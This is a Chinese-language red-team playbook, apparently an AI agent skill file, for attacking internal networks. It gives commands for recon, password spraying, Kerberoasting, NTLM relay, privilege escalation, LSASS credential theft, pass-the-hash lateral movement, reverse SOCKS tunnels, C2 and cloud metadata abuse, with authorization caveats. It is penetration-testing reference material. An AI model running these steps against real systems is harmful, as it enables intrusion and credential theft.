---
name: fusion-network-offense
description: 内网与服务器进攻流程：主机/端口/服务侦察、凭据攻击、Windows/Linux 提权、AD 枚举与 Kerberos/NTLM 攻击、横向移动、隧道代理、C2 与云/容器/数据库扩展。包含 nmap、NetExec、Impacket、BloodHound、chisel/ligolo、Privesc 检查命令与证据要求。
---

# 服务器与内网进攻流程

先确定攻击面、已有凭据和可达网段。每一步做最小验证并留证据，避免无差别爆破导致锁定或服务中断。

## 1. 侦察与资产清点

```bash
nmap -sn CIDR -oG hosts.gnmap
nmap -sV -sC -Pn -p- --min-rate 1000 TARGET -oA scan_full
nmap -sU --top-ports 100 -Pn TARGET -oA scan_udp
nmap --script smb-os-discovery,smb-enum-shares,ldap-rootdse TARGET -p 389,445 -oN enum.txt
```

Web 入口先看 `fusion-web-offense`。分类服务：

- 远程访问：RDP/3389、SSH/22、WinRM/5985/5986、VNC、Telnet、SMB；
- 目录/身份：LDAP/389/636、Kerberos/88、DNS/53、ADCS/80/443；
- 数据库/中间件：MSSQL/1433、MySQL/3306、PostgreSQL/5432、Redis/6379、MongoDB/27017、Elasticsearch/9200、Docker/2375、Kubernetes/6443/10250；
- Web 管理：Tomcat、WebLogic、Jenkins、GitLab、OA、VPN、堡垒机、监控平台；
- 邮件/文件：Exchange、SMTP、IMAP、FTP、NFS、共享目录。

输出：主机表（IP、主机名、OS、服务、版本、凭据、所属域）、可达性矩阵、高价值目标优先级。

## 2. 凭据攻击

### 2.1 口令验证与喷洒

```bash
nxc smb TARGET -u users.txt -p passwords.txt --continue-on-success
nxc smb TARGET -u user -p pass -d DOMAIN --local-auth
nxc winrm TARGET -u user -p pass
nxc ldap DC -u user -p pass --users --groups
```

- 先验证单账号/单口令，再做低频喷洒；关注锁定阈值、badPwdCount、lastLogon；
- 用户名来源：`nxc smb --users`、LDAP 匿名/已认证枚举、rpcclient、`GetNPUsers`、OSINT、邮件格式；
- 口令来源：泄露库（只在授权语境使用）、默认口令、设备手册、配置、数据库、脚本、Git 历史；
- 生成针对性候选：公司/项目/年份/季节/键盘模式；输出只在本地保存，报告脱敏。

### 2.2 Kerberos

```bash
GetNPUsers.py DOMAIN/ -usersfile users.txt -format hashcat -dc-ip DC -no-pass
GetUserSPNs.py DOMAIN/user:pass -request -dc-ip DC -outputfile kerberoast.hashes
hashcat -m 18200 asrep.hashes wordlist.txt
hashcat -m 13100 kerberoast.hashes wordlist.txt
```

- AS-REP Roasting：无预认证账号（`-m 18200`）；
- Kerberoasting：有 SPN 的服务账号（`-m 13100`）；
- 委派：未约束委派（SeMachineAccountPrivilege 或 `msDS-AllowedToDelegation`）、约束委派（S4U2Self/S4U2Proxy）、基于资源的约束委派（RBCD）；
- 票据：`.kirbi`/`.ccache` 保存并标注获取时间、来源账号、可访问服务。

### 2.3 NTLM 中继与强制认证

- 强制认证：PetitPotam、DFSCoerce、PrinterBug 等（使用前确认补丁状态）；中继到 SMB/LDAP/ADCS；
- `ntlmrelayx.py` 配置目标列表、SMB/LDAP/HTTP 中继、签名要求；
- 签名强制/EPA/通道绑定会阻止中继；先枚举 SMB signing、LDAP signing、ADCS Web Enrollment 配置；
- 中继成功结果：创建机器账号、修改 ACL、ADCS 证书、共享权限；每一步保存 LDAP/SMB 回显。

## 3. Windows / AD 提权与域路径

```powershell
whoami /all
systeminfo
net user /domain
net group "Domain Admins" /domain
nltest /dclist:DOMAIN
```

- 枚举脚本：PowerView、SharpHound、WinPEAS、Seatbelt、adPEAS；BloodHound 导入后看最短路径到 Domain Admins、高价值会话、ACL、GPO、ADCS 模板。
- 常见路径：
  - 服务配置错误：未引用路径、弱服务 DACL、可写二进制、AlwaysInstallElevated；
  - 令牌/权限：SeImpersonate/SeAssignPrimaryToken（Potato 系列）、SeBackup/SeRestore、SeDebug、SeTakeOwnership；
  - 凭据：注册表、DPAPI、GPP `cpassword`、浏览器、配置、脚本、LSASS dump、SAM/SYSTEM；
  - AD：ACL 写权限、ForceChangePassword、GenericAll、WriteDacl、GPO 修改、证书模板（ESC 系列）、Shadow Credentials、SID History、krbtgt 票据；
  - ADCS：枚举模板、可注册对象、EKU、SAN、审批权限；优先读官方配置与攻击路径，不要盲打。
- 提权后动作：确认 `whoami /priv`、`whoami /groups`、域身份、可达主机；记录新凭据和票据。

Linux：

```bash
id; uname -a; sudo -l; getcap -r / 2>/dev/null; find / -perm -4000 -type f 2>/dev/null
linpeas.sh; cat /etc/crontab; systemctl list-timers
```

关注：sudo 配置、SUID、capabilities、可写 cron/systemd、NFS root_squash、Docker 组、内核 CVE、密钥/历史文件、数据库配置。只在授权目标上验证，不做破坏性内核测试。

## 4. 横向移动与隧道

```bash
# SMB/WinRM/PSSession/PsExec/WMI（按工具可用性）
nxc smb TARGET -u user -H NTHASH
nxc winrm TARGET -u user -p pass -x "whoami"
evil-winrm -i TARGET -u user -p pass
impacket-psexec DOMAIN/user:pass@TARGET
impacket-wmiexec DOMAIN/user:pass@TARGET
ssh user@TARGET
```

- 管理共享、远程服务、计划任务、WMI、WinRM、DCOM、RDP 会话劫持；按签名/日志策略选择。
- 隧道：
  ```bash
  chisel server -p 8080 --reverse
  chisel client SERVER:8080 R:socks
  ligolo-ng proxy -selfcert
  ssh -D 1080 -N user@TARGET
  ```
- 代理链：proxychains4 配置、SOCKS5、端口转发；每段隧道记录入口/出口/可达网段。
- C2：Sliver/Mythic/Cobalt Strike 等按环境选择；记录 listener、session、空闲/心跳、日志；避免不必要的高频 beacon。
- 凭据复用：优先 Pass-the-Hash/Pass-the-Ticket/Overpass-the-Hash；每次移动验证目标服务、签名、时效。

## 5. 数据库、中间件与云/容器

数据库：

```bash
# 示例：未授权/弱口令验证，仅对目标执行
redis-cli -h TARGET -p 6379 ping
mysql -h TARGET -u root -p
psql -h TARGET -U postgres
nxc mssql TARGET -u sa -p pass -x "whoami"
```

- 关注：未授权访问、弱口令、默认口令、UDF/扩展、写文件、`xp_cmdshell`、备份文件、连接串泄露、跨库信任、数据库内存储过程。
- Redis：未授权时验证 `INFO`/`CONFIG GET dir`；谨慎使用写文件/主从复制；记录影响。
- Docker：2375 未授权、socket 挂载、privileged 容器、hostPath、`docker.sock`。
- Kubernetes：API 6443、kubelet 10250、ServiceAccount token、RBAC、Secret、hostPath、privileged、cloud metadata。
- 云：元数据服务（169.254.169.254 等）、IAM 权限、角色链、对象存储桶 ACL、CI/CD 令牌；按云厂商 API 和日志核查，不在报告中泄露真实 key。

## 6. 证据与收尾

记录：

```text
evidence/
  scan/
  screenshots/
  hashes/
  tickets/
  sessions/
  timeline.md
  credentials.redacted.md
  cleanup.md
```

- 每个新访问点：来源 host/用户/凭据/时间/命令/输出；
- 报告攻击路径图、可达资产、权限结果、证据编号；
- 清理：终止 C2/隧道、删除临时账号/文件/服务、恢复配置、撤销证书/票据（可行时）、通知相关方；
- 失败分支也要记录（签名强制、EDR 拦截、锁定、打点失败），避免重复尝试。

## 7. 深度模块与来源

- `windows-ad`（AD/ADCS/Kerberos/BloodHound）、`attack-chain`（多阶段编排）、`cloud-k8s`、`database-security`、`pwn-chain`、`edr-bypass-re`。
- 工具资料：NetExec、Impacket、BloodHound、PowerView、SharpHound、PrivescCheck、LinPEAS/WinPEAS、chisel、ligolo-ng、Sliver/Mythic；HackTricks、PayloadsAllTheThings、Red-Teaming-Toolkit、RedTeam-Tools。
